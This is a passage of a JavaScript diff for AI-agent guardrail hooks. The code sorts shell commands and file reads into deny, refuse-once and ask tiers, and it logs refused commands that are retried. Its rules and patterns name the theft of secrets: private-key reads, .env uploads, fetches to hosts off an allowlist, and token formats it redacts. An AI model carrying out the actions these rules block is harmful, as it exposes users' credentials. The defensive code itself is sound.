+  * headers). No parseable URL, or any host off the list → false. `dirs` locate the
+  * allowlist (`hookContext`).
+  */
+ function curlWgetHostAllowed(cmds, dirs) {
+   const hosts = extractUrlHosts(cmds);
+   if (hosts.length === 0) return false;
+   const bases = loadNetworkAllowlistBases(dirs);
+   return hosts.every((h) => [...bases].some((b) => hostMatchesBase(h, b)));
+ }
+
+ /** A hard-deny verdict: refused on every call, on every host. */
+ function hardVerdict(parts) {
+   return { tier: "deny", table: "hard", ...parts };
+ }
+
+ /**
+  * The tier a trimmed command falls in, first match wins:
+  *   `{ tier: "deny", table: "hard", id, what, fix }` — blocked on every host, every call;
+  *   `{ tier: "refuse-once", id, what, kind? }` — refused on the first call, run on the identical
+  *                                   retry; `kind` is `secret` (adds `path`) or `fetch` (adds
+  *                                   the same command's edit evidence `edits`);
+  *   `{ tier: "ask", id, what }`   — the production tier, which prompts where a host can;
+  *   `{ tier: "edit", edits }`     — the shell used as an edit channel (advisory only);
+  *   null                          — nothing to say (the allow tier).
+  * A lost-work row is hard unless `ctx.workAtRisk(paths, flags)` is false (`branchAtRisk` for
+  * `git branch -D`); an absent check counts as at risk. With nothing at risk a lost-work or
+  * cleanup row runs in a feature worktree and is refused once in the main checkout
+  * (`ctx.guard.location`). `edits` is the evidence from `shellEditTargets`. `host` is the
+  * hook's host; `ctx` is the call's `{ cwd, root, dirs, guard?, workAtRisk?, branchAtRisk? }`
+  * (`hookContext` through `withGuardContext`).
+  */
+ function classifyShell(c, host, ctx) {
+   if (!c) return null;
+   const st = newEvidence(ctx);
+   const cmds = shellCommands(c, st);
+   const denied = denyRule(cmds);
+   if (denied) return { tier: "deny", table: "hard", ...denied };
+   const keyRead = privateKeyContentRead(cmds);
+   if (keyRead) {
+     return hardVerdict({
+       id: "key-read",
+       what: `a command that exposes the content of ${keyRead}, a private-key file`,
+       fix: "NEVER read or send private keys through the shell. Ask the user to run the step that needs the key.",
+     });
+   }
+   const envSent = envSentOffMachine(cmds);
+   if (envSent) {
+     return hardVerdict({
+       id: "env-upload",
+       what: `a command that sends ${envSent}, an env file, off the machine`,
+       fix: "NEVER send a .env file or its values off the machine.",
+     });
+   }
+   const guard = (ctx && ctx.guard) || { mode: "chat", location: "feature" };
+   const hits = tierHits(cmds, guard.location);
+   const rows = hits.map((h) => h.rule);
+   const tiers = hits.map((h) => hitTier(h, guard.location, ctx));
+   const ownerApply = rows.find((r) => r.kind === "decisions-owner");
+   if (ownerApply && guard.mode === "managed") {
+     return hardVerdict({
+       id: ownerApply.id,
+       what: ownerApply.what,
+       fix: "NEVER apply a decision as the owner from a bkit-manage run. Ask the owner to run it.",
+     });
+   }
+   const lostAt = tiers.indexOf("hard");
+   if (lostAt >= 0) {
+     return hardVerdict({
+       id: rows[lostAt].id,
+       what: rows[lostAt].what,
+       fix: "NEVER run this while uncommitted or unpushed work could be lost. Commit or push it first.",
+     });
+   }
+   if (st.limit === "depth" || st.limit === "command-size") {
+     return hardVerdict({
+       id: "analysis-limit",
+       what: `a command whose analysis hit a limit (${st.limit}), so it could hide a guarded command`,
+       fix: "Split it into shorter commands, each within three levels of nesting and 256 KiB.",
+     });
+   }
+   const production = rows.find((r) => r.tier === "production");
+   if (production)
+     return {
+       tier: "ask",
+       id: production.id,
+       what: `${production.program} ${production.subcommands[0]}`,
+     };
+   const once = rows[tiers.indexOf("refuse-once")];
+   if (once) {
+     return {
+       tier: "refuse-once",
+       id: once.id,
+       what: once.what || `${once.program} ${once.subcommands[0]}`,
+     };
+   }
+   const secret = shellSecretRead(cmds);
+   if (secret) {
+     return {
+       tier: "refuse-once",
+       id: "secret-read",
+       kind: "secret",
+       what: `a shell read of ${secret.path}`,
+       path: secret.path,
+     };
+   }
+   if (st.limit) {
+     return {
+       tier: "refuse-once",
+       id: st.limit === "deadline" ? "analysis-deadline" : "analysis-limit-once",
+       what: `a command whose analysis hit a limit (${st.limit}), so it could hide a guarded command`,
+     };
+   }
+   const offList = usesFetch(cmds) && !curlWgetHostAllowed(cmds, ctx.dirs);
+   const edits = typeof shellEditTargets === "function" ? shellEditTargets(cmds, st) : null;
+   const found = edits !== null && hasEditEvidence(edits);
+   if (offList) {
+     const fetched = {
+       tier: "refuse-once",
+       id: "fetch",
+       kind: "fetch",
+       what: "an outbound fetch to a host off the network allowlist",
+     };
+     return found ? { ...fetched, edits } : fetched;
+   }
+   return found ? { tier: "edit", edits } : null;
+ }
+
+ // --- Secret-file read tier: shared by the Claude Code, Cursor and Google Antigravity guardrails
+ // hooks (bkit renders it from one source). Claude's settings.json `Read(...)` rows and
+ // opencode's `permission.read` map list fewer key names; each host maps a verdict to its own
+ // output shape. Needs `secretFileKind` from `guardrails-tiers.js` above it, and
+ // `withGuardContext`, `holdOrRetry` and `ADVICE_HOST_LABELS` from the parts around it.
+
+ /**
+  * The read tier for a file path (`/` or `\` separated), first match wins:
+  *   `{ tier: "hard", path }`        — a private-key file (`mayNameKeyFile`);
+  *   `{ tier: "refuse-once", path }` — an env / secrets file: `.env`, `.env.*` except
+  *                                     `.env.example`;
+  *   null                            — nothing to say.
+  */
+ function classifyRead(filePath) {
+   const p = String(filePath || "").replace(/\\/g, "/");
+   const kind = secretFileKind(p);
+   if (kind === "key") return { tier: "hard", path: p };
+   if (kind === "env") return { tier: "refuse-once", path: p };
+   return null;
+ }
+
+ /**
+  * `{ allow, reason }` for a classified read: a key file is refused on every call; an env file
+  * is refused on the first call and runs on the identical retry in the same session, which is
+  * logged. `call` is `{ hookCtx, session, agent }` (`hookCtx` from `hookContext`). On the retry
+  * `reason` is empty unless the retry log failed.
+  */
+ function readVerdict(v, host, call) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   if (v.tier === "hard") {
+     return {
+       allow: false,
+       reason: `Blocked by bkit ${label} guardrails: reading private-key material is denied.\nNEVER read ${v.path}.\nAsk the user to supply what you need without putting the key in this conversation.`,
+     };
+   }
+   const ctx = withGuardContext(call.hookCtx);
+   const text = `bkit ${label} guardrails: reading ${v.path} may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.`;
+   return holdOrRetry(
+     "guardrails",
+     call.session,
+     JSON.stringify(["read", ctx.cwd || "", v.path]),
+     text,
+     {
+       host,
+       session: call.session,
+       agent: call.agent,
+       cwd: ctx.cwd,
+       fid: ctx.guard.fid,
+       rule: "env-read",
+       command: `read ${v.path}`,
+     },
+     ctx.guard,
+   );
+ }
+
+ // --- Guard context: shared across all five guardrails hooks (bkit renders it from one
+ // source). Tells a direct chat from a `/bkit-*` workflow or a bkit-manage run, and a feature
+ // worktree from the main checkout. Needs `fs` and `path` from the host. Every lookup fails
+ // open: an error leaves the call in a chat in a feature worktree.
+
+ const GUARD_FID_RE = /^[0-9]+(?:-[a-z0-9]+)+$/;
+ const GUARD_MONTH_RE = /^[0-9]{6}$/;
+ const GUARD_LOCK_IDLE_MS = 1800 * 1000;
+ const GUARD_GIT_ENV = ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"];
+
+ /** The context a failed lookup yields. */
+ function guardDefault(root) {
+   return { mode: "chat", location: "feature", fid: null, commonDir: null, root: root || null };
+ }
+
+ /** `{ commonDir, top }` of the repository at `cwd`, or null when git cannot say. */
+ function guardGit(cwd) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync(
+     "git",
+     ["rev-parse", "--path-format=absolute", "--git-common-dir", "--show-toplevel"],
+     { cwd, env, encoding: "utf-8", timeout: 2000, stdio: ["ignore", "pipe", "ignore"] },
+   );
+   if (run.error || run.status !== 0) return null;
+   const [commonDir, top] = String(run.stdout).split("\n");
+   return commonDir && top ? { commonDir, top } : null;
+ }
+
+ /** Whether any manage run left an `active` marker, readable or not. */
+ function guardManaged(commonDir) {
+   const dir = path.join(commonDir, "bkit-outbox", "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(dir);
+   } catch {
+     // no manage folder: no managed run
+   }
+   for (const parent of parents) {
+     try {
+       if (fs.lstatSync(path.join(dir, parent, "active"), { throwIfNoEntry: false })) return true;
+     } catch {
+       // a marker that cannot be inspected counts as a managed run
+       return true;
+     }
+   }
+   return false;
+ }
+
+ /** Whether the workflow named by a lock line is IN_PROGRESS and stepped within the idle limit. */
+ function guardRunLive(mainRoot, month, fid, workflow) {
+   const rel = path.join("docs", "plans", month, "logs", fid, "status.jsonl");
+   const worktreeCopy = path.join(mainRoot, ".worktrees", fid, rel);
+   const file = fs.existsSync(worktreeCopy) ? worktreeCopy : path.join(mainRoot, rel);
+   let raw = "";
+   try {
+     raw = fs.readFileSync(file, "utf-8");
+   } catch {
+     // no status log: no evidence the holder is alive; the empty text shows no run
+   }
+   let status = null;
+   let lastAt = null;
+   for (const line of raw.split("\n")) {
+     if (line.trim() === "") continue;
+     let row;
+     try {
+       row = JSON.parse(line);
+     } catch {
+       // a malformed log shows no run
+     }
+     if (row === undefined) return false;
+     if (!row || row.workflow !== workflow) continue;
+     if (row.type === "workflow-started") status = "IN_PROGRESS";
+     else if (row.type === "workflow-done" || row.type === "workflow-failed") status = "ended";
+     if (typeof row.at === "string") lastAt = row.at;
+   }
+   const idle = lastAt ? Date.now() - Date.parse(lastAt) : Infinity;
+   return status === "IN_PROGRESS" && idle < GUARD_LOCK_IDLE_MS;
+ }
+
+ /**
+  * Whether `fid` (or, when null, any feature without its own `.worktrees/{FID}` folder) holds a
+  * live workflow lock in the main checkout.
+  */
+ function guardLockLive(mainRoot, fid) {
+   const plans = path.join(mainRoot, "docs", "plans");
+   let months = [];
+   try {
+     months = fs.readdirSync(plans).filter((m) => GUARD_MONTH_RE.test(m));
+   } catch {
+     // no plans folder: no lock
+   }
+   for (const month of months) {
+     const logs = path.join(plans, month, "logs");
+     let fids = [];
+     try {
+       fids = fid ? [fid] : fs.readdirSync(logs);
+     } catch {
+       // no logs folder in this month
+       continue;
+     }
+     for (const candidate of fids) {
+       // a feature running in its own worktree does not make the main checkout workflow context
+       if (!fid && fs.existsSync(path.join(mainRoot, ".worktrees", candidate))) continue;
+       try {
+         const line = fs.readFileSync(path.join(logs, candidate, ".lock"), "utf-8").trim();
+         const workflow = line.split(/\s+/)[1];
+         if (workflow && guardRunLive(mainRoot, month, candidate, workflow)) return true;
+       } catch {
+         // no lock for this feature
+       }
+     }
+   }
+   return false;
+ }
+
+ /**
+  * `{ mode, location, fid, commonDir, root }` for a call's `{ cwd, root, dirs }`. `mode` is
+  * `managed` (a manage `active` marker exists), `workflow` (the feature's workflow lock is
+  * live; in the main checkout, any feature's) or `chat`. `location` is `main` or `feature`.
+  */
+ function guardContext(ctx) {
+   const start = (ctx && (ctx.cwd || ctx.root)) || process.cwd();
+   try {
+     const info = guardGit(start);
+     if (!info) return guardDefault(start);
+     const mainRoot = path.dirname(info.commonDir);
+     const isMain =
+       path.basename(info.commonDir) === ".git" &&
+       fs.realpathSync(info.top) === fs.realpathSync(mainRoot);
+     const slug = path.basename(info.top);
+     const fid =
+       !isMain && path.basename(path.dirname(info.top)) === ".worktrees" && GUARD_FID_RE.test(slug)
+         ? slug
+         : null;
+     let mode = "chat";
+     if (guardManaged(info.commonDir)) mode = "managed";
+     else if (isMain ? guardLockLive(mainRoot, null) : fid && guardLockLive(mainRoot, fid)) {
+       mode = "workflow";
+     }
+     return {
+       mode,
+       location: isMain ? "main" : "feature",
+       fid,
+       commonDir: info.commonDir,
+       root: info.top,
+     };
+   } catch {
+     // the lookup failed: a chat in a feature worktree, the least restrictive context
+     return guardDefault(start);
+   }
+ }
+
+ /** Runs `git args` in `cwd` without the `GIT_*` overrides; `{ ok, out }`, never throws. */
+ function guardRunGit(cwd, args) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync("git", args, {
+     cwd,
+     env,
+     encoding: "utf-8",
+     timeout: 2000,
+     stdio: ["ignore", "pipe", "ignore"],
+   });
+   const ok = !run.error && run.status === 0;
+   return { ok, out: ok ? String(run.stdout) : "" };
+ }
+
+ /**
+  * Whether a destructive git command would throw away work: `git status` lists any change in
+  * `paths` (the whole tree when empty). A failed or timed-out check, no repository, and
+  * `flags` holding `-x` or `-X` (a clean that also removes ignored files) count as at risk.
+  */
+ function guardWorkAtRisk(cwd, paths, flags) {
+   if ((flags || []).some((f) => f === "-x" || f === "-X")) return true;
+   const args = ["status", "--porcelain=v1", "--untracked-files=normal"];
+   if (paths && paths.length > 0) args.push("--", ...paths);
+   const run = guardRunGit(cwd, args);
+   if (!run.ok) return true;
+   return run.out.trim() !== "";
+ }
+
+ /** Whether any of the branches `names` holds commits neither merged into HEAD nor on a remote; a failed check counts as at risk. */
+ function guardBranchAtRisk(cwd, names) {
+   return (names || []).some((name) => {
+     if (guardRunGit(cwd, ["merge-base", "--is-ancestor", name, "HEAD"]).ok) return false;
+     const remote = guardRunGit(cwd, ["branch", "-r", "--contains", name]);
+     return !remote.ok || remote.out.trim() === "";
+   });
+ }
+
+ /** `ctx` with its guard context under `guard`, and the work-at-risk checks, bound to the checkout, under `workAtRisk` and `branchAtRisk`. */
+ function withGuardContext(ctx) {
+   const guard = guardContext(ctx);
+   const cwd = (ctx && (ctx.cwd || ctx.root)) || guard.root || process.cwd();
+   return {
+     ...ctx,
+     guard,
+     workAtRisk: (paths, flags) => guardWorkAtRisk(cwd, paths, flags),
+     branchAtRisk: (names) => guardBranchAtRisk(cwd, names),
+   };
+ }
+
+ // --- Antigravity hook contract: identical in bkit's three Antigravity hooks (bkit renders
+ // it from one source); the Claude, Codex, Cursor and OpenCode guardrails hooks also include
+ // it for the hold-once functions (`adviseOnceDelivery`, `AG_RETRY_SUFFIX`). Needs `fs`, `os`,
+ // `path` and `crypto` in scope; the host's own code above declares them.
+ //
+ // Live-verified on the agy CLI: PreToolUse stdin is `{ conversationId, toolCall: { name,
+ // args }, workspacePaths, stepIdx, ... }` — no tool_name / tool_input / session_id / cwd.
+ // Args: IDE/CLI `view_file` AbsolutePath / StartLine / EndLine, `write_to_file` /
+ // `replace_file_content` / `multi_replace_file_content` TargetFile; App 2.0 `read_file`
+ // Path / StartLine / EndLine, `write_file` / `edit_file` Path; `run_command` CommandLine /
+ // Cwd. Stdout is `{ decision, reason }`, and only a `deny`'s reason reaches the model.
+
+ /**
+  * Antigravity's envelope in the Claude-family shape bkit's shared engines read. A payload
+  * already in that shape (a consumer's own matcher, a test) passes through unchanged.
+  */
+ function fromAntigravityPayload(payload) {
+   if (!payload || typeof payload !== "object") return payload;
+   if (!payload.toolCall) {
+     agScheduleGateRetryCleanup(payload);
+     return payload;
+   }
+   const args =
+     payload.toolCall.args && typeof payload.toolCall.args === "object" ? payload.toolCall.args : {};
+   const roots = payload.workspacePaths;
+   const root = Array.isArray(roots) && typeof roots[0] === "string" ? roots[0] : undefined;
+   const out = {
+     tool_name: payload.toolCall.name,
+     tool_input: args,
+     session_id: payload.conversationId,
+     cwd:
+       typeof args.Cwd === "string" && args.Cwd
+         ? args.Cwd
+         : typeof payload.cwd === "string" && payload.cwd
+           ? payload.cwd
+           : root,
+     workspace_roots: Array.isArray(roots) ? roots : [],
+   };
+   agScheduleGateRetryCleanup(out);
+   return out;
+ }
+
+ // Model-written labels that differ between two otherwise identical calls.
+ const AG_LABEL_ARGS = new Set(["toolAction", "toolSummary", "Description", "Instruction"]);
+
+ /** The call's identity: tool name plus its arguments, labels dropped, keys sorted. */
+ function agCallSignature(toolName, input) {
+   const args = input && typeof input === "object" ? input : {};
+   const kept = Object.keys(args)
+     .filter((k) => !AG_LABEL_ARGS.has(k))
+     .sort()
+     .map((k) => [k, args[k]]);
+   return JSON.stringify([toolName, kept]);
+ }
+
+ // One record per (hook, conversation): two hooks on the same call each let its retry through.
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function agRetryFile(hook, sessionId) {
+   const safe =
+     typeof sessionId === "string" ? sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) : "";
+   const user = typeof process.getuid === "function" ? `-${process.getuid()}` : "";
+   return path.join(
+     os.tmpdir(),
+     `bkit-antigravity-retry${user}`,
+     `${hook}.${safe || "no-session"}.json`,
+   );
+ }
+
+ /**
+  * Delivers an advisory the only way Antigravity shows one to the model: deny the call
+  * with the advisory as the reason, once. The identical call right after is the agent's
+  * retry and is allowed. Fail-open: a retry-store error allows the call — each call is
+  * its own process, so a deny it cannot record would block every retry.
+  */
+ function adviseOnce(hook, sessionId, signature, advisory) {
+   return adviseOnceDelivery(hook, sessionId, signature, advisory).decision;
+ }
+
+ const AG_RETRY_MAX = 32;
+ const AG_SHA256_HEX = /^[0-9a-f]{64}$/;
+ const AG_LOCK_STALE_MS = 250;
+ const AG_LOCK_WAIT_MS = 750;
+ const AG_LOCK_POLL_MS = 5;
+ const AG_SLEEP_BUF =
+   typeof SharedArrayBuffer === "function" ? new Int32Array(new SharedArrayBuffer(4)) : null;
+ const AG_OPEN_READ_FLAGS =
+   fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW ?? 0) | (fs.constants.O_NONBLOCK ?? 0);
+ const agHandledDeliveries = new Set();
+
+ function agIsOwnedRegular(st) {
+   if (!st || !st.isFile() || st.isSymbolicLink()) return false;
+   return typeof process.getuid !== "function" || st.uid === process.getuid();
+ }
+
+ function agRemoveOwnedRegular(file, ino) {
+   try {
+     const cur = fs.lstatSync(file, { throwIfNoEntry: false });
+     if (agIsOwnedRegular(cur) && cur.ino === ino) {
+       fs.rmSync(file, { force: true });
+     }
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agReleaseLock(lock, ino) {
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (cur && cur.ino === ino) fs.rmSync(lock, { force: true });
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agBreakStaleLock(lock, staleIno) {
+   const brk = `${lock}.break`;
+   let fd;
+   try {
+     fd = fs.openSync(brk, "wx", 0o600);
+   } catch (err) {
+     if (!err || err.code !== "EEXIST") throw err;
+     const bst = fs.lstatSync(brk, { throwIfNoEntry: false });
+     if (bst && Date.now() - bst.mtimeMs >= AG_LOCK_STALE_MS) {
+       agReleaseLock(brk, bst.ino);
+     }
+     return false;
+   }
+   let brkIno = null;
+   try {
+     brkIno = fs.fstatSync(fd).ino;
+   } finally {
+     fs.closeSync(fd);
+   }
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (!cur) return true;
+     if (cur.ino === staleIno && Date.now() - cur.mtimeMs >= AG_LOCK_STALE_MS) {
+       fs.rmSync(lock, { force: true });
+       return true;
+     }
+     return false;
+   } catch {
+     return false;
+   } finally {
+     if (brkIno !== null) agReleaseLock(brk, brkIno);
+   }
+ }
+
+ function agAcquireLock(lock) {
+   const deadline = Date.now() + AG_LOCK_WAIT_MS;
+   for (;;) {
+     try {
+       const fd = fs.openSync(lock, "wx", 0o600);
+       try {
+         return fs.fstatSync(fd).ino;
+       } finally {
+         fs.closeSync(fd);
+       }
+     } catch (err) {
+       if (!err || err.code !== "EEXIST") throw err;
+       const st = fs.lstatSync(lock, { throwIfNoEntry: false });
+       const broke =
+         st && Date.now() - st.mtimeMs >= AG_LOCK_STALE_MS ? agBreakStaleLock(lock, st.ino) : false;
+       if (Date.now() >= deadline) return null;
+       if (!broke && AG_SLEEP_BUF) Atomics.wait(AG_SLEEP_BUF, 0, 0, AG_LOCK_POLL_MS);
+     }
+   }
+ }
+
+ function agWritePendingAtomic(file, digests) {
+   const tmp = `${file}.${process.pid}.${crypto.randomBytes(6).toString("hex")}.tmp`;
+   let tmpIno = null;
+   let renamed = false;
+   try {
+     const fd = fs.openSync(tmp, "wx", 0o600);
+     try {
+       tmpIno = fs.fstatSync(fd).ino;
+       fs.fchmodSync(fd, 0o600);
+       fs.writeFileSync(fd, JSON.stringify(digests), "utf-8");
+     } finally {
+       fs.closeSync(fd);
+     }
+     fs.renameSync(tmp, file);
+     renamed = true;
+   } finally {
+     if (!renamed && tmpIno !== null) agReleaseLock(tmp, tmpIno);
+   }
+ }
+
+ function readPendingDigests(file) {
+   let fd;
+   try {
+     fd = fs.openSync(file, AG_OPEN_READ_FLAGS);
+   } catch (err) {
+     if (err && err.code === "ENOENT") return { digests: [], unlink: false };
+     return { digests: null, unlink: false };
+   }
+   let st;
+   let raw;
+   try {
+     st = fs.fstatSync(fd);
+     if (!agIsOwnedRegular(st)) return { digests: null, unlink: false };
+     raw = fs.readFileSync(fd, "utf-8").trim();
+   } finally {
+     fs.closeSync(fd);
+   }
+   if (!raw) return { digests: [], unlink: false };
+   if (AG_SHA256_HEX.test(raw)) return { digests: [raw], unlink: false };
+   let parsed;
+   try {
+     parsed = JSON.parse(raw);
+   } catch {
+     return { digests: null, unlink: true, ino: st.ino };
+   }
+   return Array.isArray(parsed) &&
+     parsed.every((d) => typeof d === "string" && AG_SHA256_HEX.test(d))
+     ? { digests: parsed, unlink: false }
+     : { digests: null, unlink: true, ino: st.ino };
+ }
+
+ function agConsumePendingDigest(hook, sessionId, signature) {
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     if (!fs.lstatSync(file, { throwIfNoEntry: false })) return false;
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return false;
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return false;
+     }
+     if (!state.digests.includes(digest)) return false;
+     const remaining = state.digests.filter((d) => d !== digest);
+     if (remaining.length === 0) fs.rmSync(file, { force: true });
+     else agWritePendingAtomic(file, remaining);
+     return true;
+   } catch {
+     return false;
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+ }
+
+ const agScheduledCleanups = new Set();
+
+ function agScheduleGateRetryCleanup(p) {
+   if (
+     typeof EDIT_TOOLS === "undefined" ||
+     !p ||
+     !EDIT_TOOLS.has(p.tool_name) ||
+     typeof queueMicrotask !== "function"
+   ) {
+     return;
+   }
+   const sid =
+     typeof dedupKey === "function"
+       ? dedupKey(p.session_id, p.agent_id)
+       : typeof p.session_id === "string"
+         ? p.session_id
+         : "no-session";
+   const sig = agCallSignature(p.tool_name, p.tool_input || {});
+   const key = `gateguard:${sid}:${sig}`;
+   if (agScheduledCleanups.has(key)) return;
+   agScheduledCleanups.add(key);
+   queueMicrotask(() => {
+     agScheduledCleanups.delete(key);
+     if (agHandledDeliveries.delete(key)) return;
+     agConsumePendingDigest("gateguard", sid, sig);
+   });
+ }
+
+ /**
+  * `adviseOnce` with its transport outcome: `{ decision, delivered, retried, storeError }`.
+  * `delivered` is true only when the call was denied with the advisory as the reason.
+  * `retried` is true only when an identical earlier call was held, so this call is its
+  * retry. An unusable retry store returns the bare allow with `storeError` true. Either
+  * allow has `delivered` false, so the caller leaves the advised targets unacknowledged.
+  */
+ function adviseOnceDelivery(hook, sessionId, signature, advisory) {
+   const allowed = (retried, storeError) => ({
+     decision: { decision: "allow" },
+     delivered: false,
+     retried,
+     storeError,
+   });
+   agHandledDeliveries.add(`${hook}:${sessionId}:${signature}`);
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   // One-way digests of pending call signatures: the retry store is in OS temp and has
+   // no TTL, so no tool argument (a shell command line with an inline secret, a file path)
+   // may rest on disk in cleartext.
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     fs.mkdirSync(path.dirname(file), { recursive: true });
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return allowed(false, true);
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return allowed(false, true);
+     }
+     const pending = state.digests;
+     if (pending.includes(digest)) {
+       const remaining = pending.filter((d) => d !== digest);
+       if (remaining.length === 0) fs.rmSync(file, { force: true });
+       else agWritePendingAtomic(file, remaining);
+       return allowed(true, false);
+     }
+     agWritePendingAtomic(file, [...pending, digest].slice(-AG_RETRY_MAX));
+   } catch {
+     return allowed(false, true);
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+   return {
+     decision: {
+       decision: "deny",
+       reason: `${advisory}${AG_RETRY_SUFFIX}`,
+     },
+     delivered: true,
+     retried: false,
+     storeError: false,
+   };
+ }
+
+ const AG_RETRY_SUFFIX =
+   "\nThis call was held once so you see this advisory. Repeat the same call to proceed.";
+
+ // --- Guard retry log: shared across all five guardrails hooks (bkit renders it from one
+ // source). Holds a refused command once through `adviseOnceDelivery` (`antigravity-hook.js`)
+ // and logs each identical retry privately under the git common dir. Needs `fs` and `path`
+ // from the host and `guardContext`'s result (`guardrails-context.js`). Never writes a
+ // tracked file, and a failed write never blocks the retry.
+
+ const RETRY_COMMAND_CHARS = 300;
+ const RETRY_SECRET_NAME = /TOKEN|SECRET|KEY|PASSWORD|PASSWD|PWD|CREDENTIAL|AUTH/i;
+ const RETRY_REDACTIONS = [
+   [/([a-z][a-z0-9+.-]*:\/\/)[^\s@]+@/gi, "$1[redacted]@"],
+   [/(Bearer\s+)[^\s'"]+/gi, "$1[redacted]"],
+   [/\b(?:gh[pousr]_|github_pat_)[A-Za-z0-9_]{20,}/g, "[redacted]"],
+   [/\bsk-[A-Za-z0-9_-]{16,}/g, "[redacted]"],
+   [/\b[0-9a-fA-F]{32,}\b/g, "[redacted]"],
+   [/\b[A-Za-z0-9_-]{40,}\b/g, "[redacted]"],
+ ];
+
+ /** `command` with secrets replaced by `[redacted]`, cut to 300 characters. */
+ function redactCommand(command) {
+   let out = String(command || "");
+   for (const [pattern, replacement] of RETRY_REDACTIONS) out = out.replace(pattern, replacement);
+   out = out.replace(/\b([A-Za-z_][A-Za-z0-9_]*)=("[^"]*"|'[^']*'|\S+)/g, (whole, name) =>
+     /^[A-Z][A-Z0-9_]*$/.test(name) || RETRY_SECRET_NAME.test(name) ? `${name}=[redacted]` : whole,
+   );
+   return Array.from(out).slice(0, RETRY_COMMAND_CHARS).join("");
+ }
+
+ /** Appends `line` to `file` in one write, creating its folder `0700` and the file `0600`. */
+ function retryAppend(file, line) {
+   fs.mkdirSync(path.dirname(file), { recursive: true, mode: 0o700 });
+   const flags =
+     fs.constants.O_WRONLY |
+     fs.constants.O_APPEND |
+     fs.constants.O_CREAT |
+     (fs.constants.O_NOFOLLOW ?? 0);
+   const fd = fs.openSync(file, flags, 0o600);
+   try {
+     fs.writeSync(fd, line);
+   } finally {
+     fs.closeSync(fd);
+   }
+ }
+
+ /** The manage run folders under `outbox` that hold an `active` marker. */
+ function retryManagedDirs(outbox) {
+   const root = path.join(outbox, "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(root);
+   } catch {
+     // no manage folder: no run to tell
+   }
+   return parents
+     .map((parent) => path.join(root, parent))
+     .filter((dir) => fs.lstatSync(path.join(dir, "active"), { throwIfNoEntry: false }));
+ }
+
+ /**
+  * Logs one retry: a line in `<git-common>/bkit-outbox/guard/retries.jsonl`, and in each
+  * active manage run's `inbox.jsonl`. `entry` is `{ host, session, agent, cwd, fid, rule,
+  * command, hold? }`. Returns `{ logged: true }`, `{ logged: false, skipped: true }` outside a
+  * git repository (no log to write), or `{ logged: false, problem }` when the write failed.
+  */
+ function logRetry(entry, guard) {
+   try {
+     if (!guard || !guard.commonDir) return { logged: false, skipped: true };
+     const at = new Date().toISOString();
+     const command = redactCommand(entry.command);
+     const row = { at, ...entry, command };
+     const outbox = path.join(guard.commonDir, "bkit-outbox");
+     retryAppend(path.join(outbox, "guard", "retries.jsonl"), `${JSON.stringify(row)}\n`);
+     for (const dir of retryManagedDirs(outbox)) {
+       const inbox = {
+         at,
+         worker: entry.agent || entry.session,
+         fid: entry.fid,
+         line: `guard retry ${entry.rule}: ${command}`,
+       };
+       retryAppend(path.join(dir, "inbox.jsonl"), `${JSON.stringify(inbox)}\n`);
+     }
+     return { logged: true };
+   } catch (err) {
+     // the log is a record, never a gate: the retry runs without it
+     return { logged: false, problem: String((err && err.message) || err) };
+   }
+ }
+
+ /**
+  * Refuses a command once, then runs its identical retry and logs it. Returns
+  * `{ allow, reason }`: `allow` false with `text` as the reason on the first call; on the
+  * retry `allow` true, with a note in `reason` when the log write failed. An unusable
+  * hold-once store lets the call run and logs it with `hold: "store-error"`.
+  */
+ function holdOrRetry(hook, key, signature, text, entry, guard) {
+   const held = adviseOnceDelivery(hook, key, signature, text);
+   if (held.delivered) return { allow: false, reason: held.decision.reason };
+   const hold = held.retried ? "retried" : "store-error";
+   const logged = logRetry({ ...entry, hold }, guard);
+   if (logged.logged || logged.skipped) return { allow: true, reason: "" };
+   return { allow: true, reason: `bkit guardrails: retry not logged (${logged.problem})` };
+ }
+
+ if (typeof lexShell !== "function") {
+   throw new Error("bkit: unrendered hook template");
+ }
+
+ function allow() {
+   return { permission: "allow" };
+ }
+
+ function ask(userMessage, agentMessage) {
+   return {
+     permission: "ask",
+     user_message: userMessage,
+     agent_message: agentMessage ?? userMessage,
+   };
+ }
+
+ function deny(userMessage, agentMessage) {
+   return {
+     permission: "deny",
+     user_message: userMessage,
+     agent_message: agentMessage ?? userMessage,
+   };
+ }
+
+ /**
+  * @param {string} cmd
+  * @param {{ cwd?: string, root?: string, dirs: string[] }} ctx the call's directories (`hookContext`)
+  */
+ function decideShell(cmd, hookCtx, session) {
+   const c = cmd.trim();
+   const ctx = withGuardContext(hookCtx);
+   const v = classifyShell(c, "cursor", ctx);
+   if (!v) return allow();
+   const advice = composeAdvice(v, "cursor", ADVICE_BUDGETS.cursor, {
+     command: c,
+     ctx,
+     session,
